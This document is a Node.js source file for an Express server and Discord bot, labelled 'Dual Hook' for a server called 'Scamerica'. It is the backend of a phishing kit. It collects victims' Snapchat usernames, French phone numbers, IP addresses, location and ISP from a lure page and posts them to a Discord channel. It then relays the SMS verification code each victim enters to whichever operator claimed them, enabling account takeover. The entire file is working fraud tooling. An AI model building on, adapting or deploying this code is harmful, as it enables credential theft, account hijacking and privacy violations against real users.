const express = require("express");
const cors = require("cors");
const path = require("path");
const crypto = require("crypto");
const { Client, GatewayIntentBits, ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder } = require("discord.js");

/* ============ CONFIG ============ */
const PORT = process.env.PORT || 3000;
const DISCORD_TOKEN = process.env.DISCORD_TOKEN;

const PING_HERE = "@here";
const PING_USER_ID = "184431122157928449";

if (!DISCORD_TOKEN) { console.error("❌ DISCORD_TOKEN manquant"); process.exit(1); }

/* ============ CONFIG DES PAGES ============ */
const PAGE_TOKENS = {
    "566a163e-e257-4b79-8297-0285ab6c7ed5": {
        channelId: "1586465281323303135",
    },
};

/* ============ STOCKAGE ============ */
const sessions = new Map();
const codeSessions = new Map();

setInterval(() => {
    const now = Date.now();
    for (const [id, s] of sessions.entries()) {
        if (now - s.createdAt > 30 * 60 * 1000) sessions.delete(id);
    }
    for (const [id, s] of codeSessions.entries()) {
        if (now - s.createdAt > 30 * 60 * 1000) codeSessions.delete(id);
    }
}, 5 * 60 * 1000);

/* ============ RATE LIMIT ============ */
const rateLimits = new Map();
function rateLimit(ipHash, maxPerMinute = 10) {
    const now = Date.now();
    const windowStart = now - 60000;
    let timestamps = rateLimits.get(ipHash) || [];
    timestamps = timestamps.filter(t => t > windowStart);
    if (timestamps.length >= maxPerMinute) return false;
    timestamps.push(now);
    rateLimits.set(ipHash, timestamps);
    return true;
}
setInterval(() => {
    const now = Date.now();
    for (const [ip, ts] of rateLimits.entries()) {
        const filtered = ts.filter(t => t > now - 60000);
        if (filtered.length === 0) rateLimits.delete(ip);
        else rateLimits.set(ip, filtered);
    }
}, 2 * 60 * 1000);

/* ============ EXPRESS ============ */
const app = express();
app.use(cors({ origin: "*", methods: ["GET", "POST"], allowedHeaders: ["Content-Type"] }));
app.use(express.json({ limit: "10kb" }));
app.use(express.static(path.join(__dirname, "public")));

function getClientHash(req) {
    const ip = req.headers["x-forwarded-for"]?.split(",")[0]?.trim() || req.socket.remoteAddress || "unknown";
    return crypto.createHash("sha256").update(ip).digest("hex").slice(0, 16);
}

/* ============ ROUTES ============ */
app.get("/health", (req, res) => res.json({ ok: true, uptime: process.uptime() }));

app.post("/api/session", async (req, res) => {
    try {
        const clientHash = getClientHash(req);
        if (!rateLimit(clientHash, 5)) {
            return res.status(429).json({ error: "Trop de requêtes." });
        }

        const { username, phone, operator, ip, country, city, region, isp, userAgent, pageToken } = req.body;

        if (!pageToken || !PAGE_TOKENS[pageToken]) {
            return res.status(403).json({ error: "Token invalide" });
        }
        const pageConfig = PAGE_TOKENS[pageToken];
        const { channelId } = pageConfig;

        if (!username || typeof username !== "string" || username.length < 2 || username.length > 50) {
            return res.status(400).json({ error: "Pseudo invalide" });
        }
        if (!phone || typeof phone !== "string" || !/^\+33\d{9}$/.test(phone)) {
            return res.status(400).json({ error: "Numéro invalide" });
        }

        let channel;
        try {
            channel = await client.channels.fetch(channelId);
            console.log(`✅ Salon trouvé : #${channel.name} (${channelId})`);
        } catch (err) {
            console.error(`❌ Salon ${channelId} inaccessible : ${err.message}`);
            return res.status(500).json({ error: "Configuration invalide" });
        }

        const sessionId = crypto.randomBytes(24).toString("hex");
        const codeSessionId = crypto.randomBytes(24).toString("hex");

        sessions.set(sessionId, {
            status: "pending",
            channelId,
            pageToken,
            clientHash,
            createdAt: Date.now(),
            codeSessionId: codeSessionId,
            messageId: null,
            claimerId: null,
            claimedAt: null,
            data: {
                username: String(username).slice(0, 50),
                phone: String(phone).slice(0, 20),
                ip: String(ip || "Inconnue").slice(0, 45),
                country: String(country || "—").slice(0, 60),
                city: String(city || "—").slice(0, 60),
                region: String(region || "—").slice(0, 60),
                isp: String(isp || "—").slice(0, 100),
            }
        });

        const message = await sendChannelMessage(sessionId, channelId, sessions.get(sessionId).data);
        sessions.get(sessionId).messageId = message.id;

        res.json({ sessionId, status: "pending" });
    } catch (err) {
        console.error("Erreur /api/session :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

app.get("/api/session/:id", (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) return res.status(400).json({ error: "ID invalide" });
    const session = sessions.get(id);
    if (!session) return res.status(404).json({ error: "Session introuvable ou expirée" });
    res.json({ status: session.status });
});

app.post("/api/session/:id/code", async (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) return res.status(400).json({ error: "ID invalide" });

    const session = sessions.get(id);
    if (!session) return res.status(404).json({ error: "Session introuvable" });
    if (session.status !== "accepted") {
        return res.status(403).json({ error: "Le code n'est pas encore attendu (FM pas encore prise en charge ou code non envoyé)" });
    }

    const { code } = req.body;
    if (!code || typeof code !== "string" || !/^\d{4,6}$/.test(code)) {
        return res.status(400).json({ error: "Code invalide (4 ou 6 chiffres)" });
    }

    try {
        codeSessions.set(session.codeSessionId, {
            status: "pending",
            phoneSessionId: id,
            code: String(code),
            channelId: session.channelId,
            claimerId: session.claimerId,
            createdAt: Date.now(),
            data: session.data
        });

        await sendCodeDM(session.codeSessionId, session.claimerId, session.channelId, {
            ...session.data,
            code
        });

        res.json({ codeSessionId: session.codeSessionId, status: "pending" });
    } catch (err) {
        console.error("Erreur envoi code :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

app.get("/api/code-session/:id", (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) return res.status(400).json({ error: "ID invalide" });
    const codeSession = codeSessions.get(id);
    if (!codeSession) return res.status(404).json({ error: "Session introuvable ou expirée" });
    res.json({ status: codeSession.status });
});

app.listen(PORT, () => {
    console.log(`🚀 Serveur démarré sur le port ${PORT}`);
});

/* ============ BOT DISCORD ============ */
const client = new Client({
    intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages, GatewayIntentBits.MessageContent]
});

client.once("ready", () => {
    console.log(`✅ Bot connecté en tant que ${client.user.tag}`);
    console.log(`📋 Servi dans ${client.guilds.cache.size} serveur(s)`);
    console.log(`🔐 ${Object.keys(PAGE_TOKENS).length} page(s) configurée(s)`);
    client.user.setActivity("Bot Dual Hook du serveur Scamerica", { type: 3 });
});

client.on("interactionCreate", async (interaction) => {
    if (!interaction.isButton()) return;

    const [action, rawId] = interaction.customId.split(":");

    let session, isCodeSession = false, sessionId = rawId;
    if (rawId && rawId.startsWith("code_")) {
        isCodeSession = true;
        sessionId = rawId.replace("code_", "");
        session = codeSessions.get(sessionId);
    } else {
        session = sessions.get(sessionId);
    }

    if (!session) {
        return interaction.reply({ content: "⚠️ Session introuvable ou expirée.", ephemeral: true });
    }

    /* ============ 1. PRENDRE EN CHARGE LA FM (dans le salon) ============ */
    if (action === "claim" && !isCodeSession) {
        await interaction.deferReply({ ephemeral: true });

        if (session.claimerId || session.status !== "pending") {
            return interaction.editReply({ content: "❌ Cette FM a déjà été prise en charge par quelqu'un d'autre." });
        }

        session.status = "claimed";
        session.claimerId = interaction.user.id;
        session.claimedAt = Date.now();

        try {
            const user = await client.users.fetch(interaction.user.id);
            await user.send({
                embeds: [buildFullDetailsEmbed(session.data)],
                components: [buildCodeSentRow(sessionId)]
            });

            if (interaction.message) {
                await interaction.message.edit({
                    content: `🔒 FM prise en charge par <@${interaction.user.id}> — suite en MP.`,
                    embeds: interaction.message.embeds,
                    components: [disabledClaimRow()]
                });
            }

            await interaction.editReply({ content: "✅ FM prise en charge ! Regarde tes MP." });
        } catch (e) {
            console.error("DM failed:", e);
            session.status = "pending";
            session.claimerId = null;
            session.claimedAt = null;
            await interaction.editReply({ content: "❌ Impossible de t'envoyer un MP. Active tes MP puis réessaie." });
        }
        return;
    }

    /* ============ 2. "J'AI ENVOYÉ LE CODE" (en MP) ============ */
    if (action === "code_sent" && !isCodeSession) {
        if (interaction.user.id !== session.claimerId) {
            return interaction.reply({ content: "❌ Pas autorisé.", ephemeral: true });
        }
        if (session.status !== "claimed") {
            return interaction.reply({ content: "⚠️ Déjà validé ou statut invalide.", ephemeral: true });
        }

        session.status = "accepted"; // ✅ Débloque l'écran code sur le site

        await interaction.update({
            content: "✅ **Code envoyé confirmé.**\n> En attente que l'utilisateur saisisse le code sur le site...\n> Tu recevras un nouveau MP avec le code dès qu'il l'aura entré.",
            embeds: interaction.message.embeds,
            components: []
        });
        return;
    }

    /* ============ 3. VALIDER LE CODE (en MP) ============ */
    if (action === "accept" && isCodeSession) {
        if (interaction.user.id !== session.claimerId) {
            return interaction.reply({ content: "❌ Pas autorisé.", ephemeral: true });
        }
        if (session.status !== "pending") {
            return interaction.reply({ content: "⚠️ Déjà traitée.", ephemeral: true });
        }
        session.status = "accepted";
        await interaction.update({
            content: "✅ **Code validé.** FM terminée.",
            embeds: interaction.message.embeds,
            components: []
        });
        return;
    }

    /* ============ 4. REFUSER LE CODE (en MP) ============ */
    if (action === "deny" && isCodeSession) {
        if (interaction.user.id !== session.claimerId) {
            return interaction.reply({ content: "❌ Pas autorisé.", ephemeral: true });
        }
        if (session.status !== "pending") {
            return interaction.reply({ content: "⚠️ Déjà traitée.", ephemeral: true });
        }
        session.status = "denied";
        await interaction.update({
            content: "❌ **Code refusé.** FM terminée.",
            embeds: interaction.message.embeds,
            components: []
        });
        return;
    }
});

client.login(DISCORD_TOKEN);

/* ============ EMBEDS & BUTTONS ============ */
function buildAdminPing() {
    return `${PING_HERE} <@${PING_USER_ID}>`;
}

function codeBlock(txt) { return "```\n" + txt + "\n```"; }

function formatLocation(data) {
    const parts = [data.city, data.region, data.country].filter(x => x && x !== "—");
    return parts.length > 0 ? parts.join(", ") : "Non disponible";
}

function formatIsp(data) {
    return (data.isp && data.isp !== "—") ? data.isp : "Non disponible";
}

// Salon : uniquement pseudo + numéro
function buildChannelEmbed(data) {
    return new EmbedBuilder()
        .setAuthor({ name: "📱 Nouvelle FM" })
        .setTitle("**Snap+ — En attente de prise en charge**")
        .setDescription("> Clique sur **🔒 Prendre en charge la fm** pour recevoir les infos en MP.")
        .setColor(0x2F3136)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false }
        )
        .setFooter({ text: "Eclipse Facture • En attente de prise en charge" })
        .setTimestamp();
}

// MP 1 : toutes les infos
function buildFullDetailsEmbed(data) {
    return new EmbedBuilder()
        .setAuthor({ name: "📱 FM prise en charge — Infos complètes" })
        .setTitle("**Snap+ — Détails de la FM**")
        .setDescription("> Tu as pris en charge cette FM.\n> Envoie le code par SMS à l'utilisateur puis clique sur **📨 J'ai envoyé le code**.")
        .setColor(0x2F3136)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip), inline: false },
            { name: "📍  Localisation", value: codeBlock(formatLocation(data)), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock(formatIsp(data)), inline: true }
        )
        .setFooter({ text: "Eclipse Facture • Étape 1/2" })
        .setTimestamp();
}

// MP 2 : validation du code
function buildCodeEmbed(data) {
    return new EmbedBuilder()
        .setAuthor({ name: "🔢 Code saisi par l'utilisateur" })
        .setTitle("**Snap+ — Validation du code**")
        .setDescription("> L'utilisateur a saisi un code sur le site.\n> Clique sur **✅ Valider le code** ou **❌ Refuser le code**.")
        .setColor(0x2F3136)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: "🔢  Code saisi", value: codeBlock(data.code), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip), inline: false },
            { name: "📍  Localisation", value: codeBlock(formatLocation(data)), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock(formatIsp(data)), inline: true }
        )
        .setFooter({ text: "Eclipse Facture • Étape 2/2" })
        .setTimestamp();
}

function buildClaimRow(sessionId) {
    return new ActionRowBuilder().addComponents(
        new ButtonBuilder()
            .setCustomId(`claim:${sessionId}`)
            .setLabel("Prendre en charge la fm")
            .setEmoji("🔒")
            .setStyle(ButtonStyle.Primary)
    );
}

function disabledClaimRow() {
    return new ActionRowBuilder().addComponents(
        new ButtonBuilder()
            .setCustomId("disabled_claim")
            .setLabel("FM déjà prise en charge")
            .setEmoji("🔒")
            .setStyle(ButtonStyle.Secondary)
            .setDisabled(true)
    );
}

function buildCodeSentRow(sessionId) {
    return new ActionRowBuilder().addComponents(
        new ButtonBuilder()
            .setCustomId(`code_sent:${sessionId}`)
            .setLabel("J'ai envoyé le code")
            .setEmoji("📨")
            .setStyle(ButtonStyle.Success)
    );
}

function buildCodeRow(codeSessionId) {
    return new ActionRowBuilder().addComponents(
        new ButtonBuilder()
            .setCustomId(`accept:code_${codeSessionId}`)
            .setLabel("Valider le code")
            .setEmoji("✅")
            .setStyle(ButtonStyle.Success),
        new ButtonBuilder()
            .setCustomId(`deny:code_${codeSessionId}`)
            .setLabel("Refuser le code")
            .setEmoji("❌")
            .setStyle(ButtonStyle.Danger)
    );
}

async function sendChannelMessage(sessionId, channelId, data) {
    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (!channel) throw new Error(`Salon ${channelId} introuvable`);
    return await channel.send({
        content: buildAdminPing(),
        embeds: [buildChannelEmbed(data)],
        components: [buildClaimRow(sessionId)]
    });
}

async function sendCodeDM(codeSessionId, claimerId, channelId, data) {
    const embed = buildCodeEmbed(data);
    const row = buildCodeRow(codeSessionId);

    if (claimerId) {
        try {
            const user = await client.users.fetch(claimerId);
            await user.send({ embeds: [embed], components: [row] });
            console.log(`✅ Code envoyé en MP à ${user.tag}`);
            return;
        } catch (e) {
            console.warn(`⚠️ MP impossible pour code ${codeSessionId}: ${e.message}`);
        }
    }

    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (channel) {
        await channel.send({
            content: `⚠️ MP impossible pour <@${claimerId}> — code envoyé ici.\n${buildAdminPing()}`,
            embeds: [embed],
            components: [row]
        });
    }
}
